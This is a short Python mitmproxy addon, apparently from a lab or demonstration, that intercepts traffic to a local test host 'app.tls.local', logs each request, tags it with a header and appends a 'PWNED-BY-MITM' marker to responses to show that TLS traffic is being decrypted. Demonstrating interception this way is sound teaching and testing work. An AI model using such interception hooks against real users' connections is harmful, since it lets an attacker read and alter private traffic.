# mitmproxy addon — proves the attacker is decrypting the victim's traffic.
# For every request to app.tls.local it logs the request and injects a
# visible marker into the response body, so the MITM is obvious.
from mitmproxy import http


def request(flow: http.HTTPFlow) -> None:
    if flow.request.pretty_host == "app.tls.local":
        print(f"[ATTACKER] INTERCEPTED: {flow.request.method} {flow.request.pretty_url}")
        flow.request.headers["X-Intercepted-By"] = "attacker-proxy"


def response(flow: http.HTTPFlow) -> None:
    if flow.request.pretty_host == "app.tls.local" and flow.response is not None:
        text = flow.response.get_text()
        if text is not None:
            flow.response.set_text(
                text + "<!-- PWNED-BY-MITM: this page travelled through the attacker. -->\n"
            )
